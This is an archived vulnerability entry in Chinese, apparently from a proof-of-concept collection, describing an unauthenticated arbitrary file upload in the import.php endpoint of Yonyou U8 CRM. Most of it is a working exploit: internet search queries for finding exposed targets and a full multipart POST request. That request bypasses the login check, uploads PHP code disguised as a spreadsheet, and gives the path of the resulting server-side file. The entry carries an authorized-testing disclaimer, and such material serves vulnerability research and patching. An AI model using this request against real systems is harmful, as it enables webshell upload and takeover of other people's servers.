---
title: 用友CRM客户关系管理系统import.php存在任意文件上传漏洞
cve: ''
severity: 严重
type: 任意文件上传
vendor: 用友
product: 用友CRM客户关系管理系统
published: '2024-07-19'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7574.html
biupoc_url: https://poc.biu.life/ti/AGcPN7PwonRNeENNy1Z9edz28fOUrJSK9wqHJ-usere10hxxRL_856IsJjNL8QKofyPyFkm1Gsi7fm3-euYcIUO3XDaAm8KAOxY7rgg78fTmRF6VBWAF7xgfIcUlTknPQx01Xg
references:
- https://www.ddpoc.com/DVB-2024-7574.html
---

# 用友CRM客户关系管理系统import.php存在任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AGcPN7PwonRNeENNy1Z9edz28fOUrJSK9wqHJ-usere10hxxRL_856IsJjNL8QKofyPyFkm1Gsi7fm3-euYcIUO3XDaAm8KAOxY7rgg78fTmRF6VBWAF7xgfIcUlTknPQx01Xg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：任意文件上传
- **影响产品**：用友CRM客户关系管理系统
- **收录日期**：2024-07-19
- **PoC 状态**：Public

## 描述

用友U8 CRM客户关系管理系统是一款专业的企业级CRM软件，旨在帮助企业高效管理客户关系、提升销售业绩和提供优质的客户服务。用友 U8 CRM客户关系管理系统import.php文件存在任意文件上传和任意文件读取漏洞，攻击者通过漏洞可以获取到服务器权限。

## PoC

```http
# 用友CRM客户关系管理系统import.php存在任意文件上传漏洞



用友CRM客户关系管理系统import.php存在任意文件上传漏洞，未经身份验证的攻击者通过漏洞上传webshell文件，从而获取到服务器权限。



## hunter



```yaml

app.name="用友 CRM"

```



## fofa



```yaml

body="用友U8CRM"

```



## poc



```yaml

POST /crmtools/tools/import.php?DontCheckLogin=1&issubmit=1 HTTP/1.1

Host: 

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/108.0.5359.125 Safari/537.36

Content-Length: 277

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7

Accept-Encoding: gzip, deflate

Accept-Language: zh-CN,zh;q=0.9

Connection: close

Content-Type: multipart/form-data; boundary=----WebKitFormBoundarye0z8QbHs79gL8vW5

Upgrade-Insecure-Requests: 1



------WebKitFormBoundarye0z8QbHs79gL8vW5

Content-Disposition: form-data; name="xfile"; filename="11.xls"



<?php phpinfo();?>

------WebKitFormBoundarye0z8QbHs79gL8vW5

Content-Disposition: form-data; name="combo"



help.php

------WebKitFormBoundarye0z8QbHs79gL8vW5--

```



![image-20240719191343917](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202407191913006.png)



文件路径：`http://ip/tmpfile/help.php`
```

独立文件：[`pocs/2024/2024_用友crm客户关系管理系统import-php存在任意文件上传漏洞.http`](../../pocs/2024/2024_用友crm客户关系管理系统import-php存在任意文件上传漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-7574.html
